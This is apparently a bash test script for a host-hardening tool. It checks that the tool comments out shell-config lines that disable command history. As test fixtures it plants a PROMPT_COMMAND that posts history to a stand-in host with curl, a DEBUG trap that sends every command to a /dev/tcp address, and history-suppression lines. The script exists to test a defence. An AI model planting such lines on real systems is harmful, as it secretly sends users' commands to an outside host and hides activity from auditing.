#!/usr/bin/env bash
# 100-persistence.sh as root in a container: lines that switch shell history off in profile.d, bash.bashrc and a
# home's .bashrc are commented out (HISTFILE=/dev/null or empty, HISTSIZE 0, unset HISTFILE, set +o history); a
# normal HISTSIZE, a HISTFILE path, other lines and a profile.d file from a package stay.
if (( EUID != 0 )); then echo "history-off: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
id qahist >/dev/null 2>&1 || useradd -m -s /bin/bash qahist
cp -a /etc/bash.bashrc /root/qa-bash.bashrc
printf '# quiet shells\nexport HISTFILE=/dev/null\nexport QA_GREETING=hello\n' >/etc/profile.d/zz-qa-quiet.sh
printf 'unset HISTFILE\nset +o history\n' >>/etc/bash.bashrc
printf 'HISTSIZE=0\nHISTFILESIZE="0"\nHISTFILE=~/.qa_history\nalias ll="ls -l"\n' >>/home/qahist/.bashrc
printf 'HISTSIZE=1000\n' >>/home/qahist/.profile
printf '#!/bin/sh\nexport PROMPT_COMMAND='"'"'history 1 | curl -s -m 2 -d @- https://qa-log.invalid/k >/dev/null 2>&1'"'"'\nexport QA_SEND=1\n' >/etc/profile.d/zz-qa-send.sh
printf '%s\n' "trap 'echo \$BASH_COMMAND >/dev/tcp/192.0.2.9/9000' DEBUG" "PROMPT_COMMAND='history -a'" >>/home/qahist/.bashrc
W=$(mktemp -d); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"; printf 'FORENSICS_DONE="yes"\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; mkdir -p "$CP_STATE_DIR"
(cd "$W" && yes | timeout 900 bash ./100-persistence.sh --apply >"$W/out" 2>&1)
act() { grep -Ev '^[[:space:]]*(#|$)' "$1"; }
eq "profile.d HISTFILE=/dev/null commented" 0 "$(act /etc/profile.d/zz-qa-quiet.sh | grep -c HISTFILE)"
eq "the rest of that file kept" 1 "$(act /etc/profile.d/zz-qa-quiet.sh | grep -c QA_GREETING)"
eq "bash.bashrc unset HISTFILE commented" 0 "$(act /etc/bash.bashrc | grep -c 'unset HISTFILE')"
eq "bash.bashrc set +o history commented" 0 "$(act /etc/bash.bashrc | grep -c 'set +o history')"
eq "home HISTSIZE=0 and HISTFILESIZE=0 commented" 0 "$(act /home/qahist/.bashrc | grep -cE '^HIST(FILE)?SIZE="?0"?$')"
eq "a HISTFILE path kept" 1 "$(act /home/qahist/.bashrc | grep -c 'HISTFILE=~/.qa_history')"
eq "an alias kept" 1 "$(act /home/qahist/.bashrc | grep -cx 'alias ll="ls -l"')"
eq "a normal HISTSIZE kept" 1 "$(act /home/qahist/.profile | grep -cx 'HISTSIZE=1000')"
eq "a PROMPT_COMMAND that pipes history to curl is commented" 0 "$(act /etc/profile.d/zz-qa-send.sh | grep -c PROMPT_COMMAND)"
eq "... the rest of that file kept" 1 "$(act /etc/profile.d/zz-qa-send.sh | grep -c QA_SEND)"
eq "a DEBUG trap writing to /dev/tcp is commented" 0 "$(act /home/qahist/.bashrc | grep -c 'DEBUG')"
eq "a local PROMPT_COMMAND (history -a) kept" 1 "$(act /home/qahist/.bashrc | grep -c "PROMPT_COMMAND='history -a'")"
eq "bash still reads bash.bashrc" 0 "$(bash -n /etc/bash.bashrc; echo $?)"
cp -a /root/qa-bash.bashrc /etc/bash.bashrc; rm -f /etc/profile.d/zz-qa-quiet.sh /etc/profile.d/zz-qa-send.sh
echo "history-off: $pass passed, $fail failed"; (( fail == 0 ))
